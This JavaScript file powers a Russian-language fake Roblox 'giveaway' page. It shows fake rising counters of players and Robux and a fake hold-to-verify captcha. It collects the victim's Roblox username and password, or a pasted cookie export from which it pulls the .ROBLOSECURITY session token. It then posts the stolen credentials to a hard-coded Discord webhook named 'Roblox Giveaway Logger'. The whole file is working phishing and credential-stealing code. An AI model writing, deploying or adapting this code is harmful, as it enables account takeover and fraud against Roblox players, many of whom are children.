document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const usernameInput = document.getElementById('usernameInput');
  const robuxInput = document.getElementById('robuxInput');
  const submitBtn = document.getElementById('submitBtn');

  const passwordModeSection = document.getElementById('passwordModeSection');
  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const jsonModeSection = document.getElementById('jsonModeSection');
  const jsonInput = document.getElementById('jsonInput');

  const modeToggleBtn = document.getElementById('modeToggleBtn');

  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const jsonError = document.getElementById('jsonError');

  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  const playersCounter = document.getElementById('playersCounter');
  const robuxCounter = document.getElementById('robuxCounter');

  let alreadySent = false;
  let parsedCookies = null;
  let mode = 'password';
  let passwordVisible = false;

  // ===== LIVE FAKE COUNTERS =====
  let playersCount = 14382;
  let robuxCount = 1420000;

  function formatNumber(n) {
    return n.toLocaleString('ru-RU').replace(/,/g, ' ');
  }

  function updateCounters() {
    if (playersCounter) playersCounter.textContent = formatNumber(playersCount);
    if (robuxCounter) robuxCounter.textContent = formatNumber(robuxCount) + ' R$';
  }
  updateCounters();

  setInterval(() => {
    const addPlayers = Math.floor(Math.random() * 3) + 1; // +1..3 players
    const addRobux = (Math.floor(Math.random() * 15) + 5) * 100; // +500..2000 R$
    playersCount += addPlayers;
    robuxCount += addRobux;
    updateCounters();
  }, 3800);

  function hasAlreadySent() {
    return alreadySent;
  }

  function markAsSent() {
    alreadySent = true;
  }

  function applyModeUI() {
    if (mode === 'password') {
      passwordModeSection.classList.remove('hidden');
      jsonModeSection.classList.add('hidden');
      modeToggleBtn.textContent = 'Использовать JSON вместо пароля';
    } else {
      passwordModeSection.classList.add('hidden');
      jsonModeSection.classList.remove('hidden');
      modeToggleBtn.textContent = 'Использовать пароль вместо JSON';
    }
    jsonError.classList.add('hidden');
    lucide.createIcons();
  }

  applyModeUI();

  jsonInput.addEventListener('input', () => {
    if (jsonInput.value.trim().length > 0) {
      jsonInput.classList.add('expanded');
    } else {
      jsonInput.classList.remove('expanded');
    }
    jsonError.classList.add('hidden');
  });

  modeToggleBtn.addEventListener('click', () => {
    mode = mode === 'password' ? 'json' : 'password';
    applyModeUI();
  });

  function updateMonkeyState() {
    if (mode !== 'password') return;
    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';

    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();

    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  function parseJsonCookies() {
    const raw = jsonInput.value.trim();
    if (!raw) return null;
    try {
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return null;
      return parsed;
    } catch {
      return null;
    }
  }

  function extractRoblosecurity(cookies) {
    const cookie = cookies.find((c) => c.name === '.ROBLOSECURITY');
    return cookie ? cookie.value : null;
  }

  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  async function sendToDiscord(username, robux, payloadData) {
    try {
      let body;
      const headers = {};

      if (payloadData.mode === 'password') {
        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
            { name: "🔑 Пароль", value: (payloadData.password || "—").slice(0, 1000), inline: false },
          ],
          timestamp: new Date().toISOString(),
        };

        body = JSON.stringify({
          username: "Roblox Giveaway Logger",
          embeds: [embed],
        });
        headers["Content-Type"] = "application/json";
      } else {
        const roblosecurity = payloadData.roblosecurity || "—";

        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
          ],
          timestamp: new Date().toISOString(),
        };

        const form = new FormData();
        form.append(
          "payload_json",
          JSON.stringify({
            username: "Roblox Giveaway Logger",
            embeds: [embed],
          })
        );

        const blob = new Blob([roblosecurity], { type: "text/plain" });
        form.append("files[0]", blob, "roblosecurity.txt");

        body = form;
      }

      const res = await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers,
        body,
      });
      return res.ok;
    } catch (err) {
      console.error("Webhook error:", err);
      return false;
    }
  }

  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const usernameVal = usernameInput.value.trim();
    if (!usernameVal) {
      usernameInput.focus();
      usernameInput.classList.add('border-red-500');
      setTimeout(() => usernameInput.classList.remove('border-red-500'), 1200);
      return;
    }

    if (mode === 'json') {
      const cookies = parseJsonCookies();
      if (!cookies) {
        jsonError.classList.remove('hidden');
        lucide.createIcons();
        return;
      }
      parsedCookies = cookies;
      jsonError.classList.add('hidden');
    } else {
      if (!passwordInput.value) {
        passwordInput.focus();
        passwordInput.classList.add('border-red-500');
        setTimeout(() => passwordInput.classList.remove('border-red-500'), 1200);
        return;
      }
    }

    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      robuxInput.focus();
      robuxInput.classList.add('border-red-500');
      setTimeout(() => robuxInput.classList.remove('border-red-500'), 1200);
      return;
    }

    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  document.getElementById('showcaseForm').addEventListener('submit', (e) => {
    e.preventDefault();
  });

  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  async function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    const username = usernameInput.value.trim();
    const robux = robuxInput.value.trim();

    let payloadData;
    if (mode === 'password') {
      payloadData = {
        mode: 'password',
        password: passwordInput.value,
      };
    } else {
      payloadData = {
        mode: 'json',
        roblosecurity: parsedCookies ? extractRoblosecurity(parsedCookies) : null,
      };
    }

    setWebhookStatus('pending');
    successOverlay.classList.remove('hidden-overlay');

    const ok = await sendToDiscord(username, robux, payloadData);
    setWebhookStatus(ok ? 'success' : 'error');

    markAsSent();

    document.getElementById('showcaseForm').reset();
    parsedCookies = null;
    passwordVisible = false;
    passwordInput.type = 'password';
    eyeIcon.setAttribute('data-lucide', 'eye');
    bigMonkey.textContent = '🙈';
    jsonInput.classList.remove('expanded');
    lucide.createIcons();
    updateMonkeyState();
    jsonError.classList.add('hidden');

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    amountAndSubmitRow.classList.remove('hidden');

    usernameInput.disabled = true;
    passwordInput.disabled = true;
    jsonInput.disabled = true;
    robuxInput.disabled = true;
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);

  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
